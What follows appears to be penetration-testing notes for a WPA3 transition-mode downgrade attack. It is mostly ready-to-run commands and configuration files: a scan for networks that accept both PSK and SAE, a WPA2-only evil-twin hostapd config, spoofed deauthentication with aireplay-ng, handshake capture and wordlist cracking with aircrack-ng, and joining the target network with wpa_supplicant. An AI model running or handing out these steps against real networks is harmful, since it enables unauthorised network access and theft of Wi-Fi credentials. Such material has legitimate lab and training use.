# WPA3 Downgrade Attack

**If one passphrase serves both SAE and PSK, cracking the WPA2 handshake here yields the WPA3 credential.**

### 1) Identify Transition Mode in a scan

Scan for networks

```
sudo airodump-ng -c NUM wlan0mon
```

Look for WPA3 networks that also support transition mode

```
sudo iw dev wlan1 scan | grep -A10 'SSID: SSID_NAME' | grep -E 'SSID|Authentication'
```

We should look for:

**Authentication suites: PSK SAE**

### 2) Stand up a WPA2-Only Evil Twin

Create a /tmp/rogue_it.conf file

```
interface=wlan2
ssid=TARGET_SSID
hw_mode=g
channel=NUM_SAME_AS_TARGET
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=password123
```

Launch the rogue access point against that configuration

```
sudo /usr/bin/hostapd /tmp/rogue_it.conf
```

### 3) Force a reconnection

Run a deauth attack that is spoofed to come from the real access point to evict it

```
sudo aireplay-ng -0 BURST_NUM -a TARGET_BSSID -c TARGET_STATION wlan0mon
```

### 4) Confirm and crack the downgraded handshake recorded by the hostapd-mana terminal

Capture traffic from our evil twin rogue access point to verify the WPA2 handshake against our rogue BSSID.

```
sudo airodump-ng -c TARGET_CHANNEL_NUM --bssid EVIL_TWIN_WPA2_BSSID -w downgrade wlan0mon
```

Crack handshake

```
sudo aircrack-ng -w /home/user/wordlists/wifi-passwords.txt -b EVIL_TWIN_WPA2_BSSID downgrade-*.cap
```

### 5) Connect over WPA2 

Create a wpa_supplicant configuration (/tmp/it-admin.conf)

```
network={
    ssid="IT-Admin"
    key_mgmt=WPA-PSK
    psk="<passphrase>"
    ieee80211w=1
}
```

Connect to network

```
sudo wpa_supplicant -i wlan1 -c /tmp/it-admin.conf
```
```
sudo dhclient wlan1
```
```
ip addr show wlan1
```
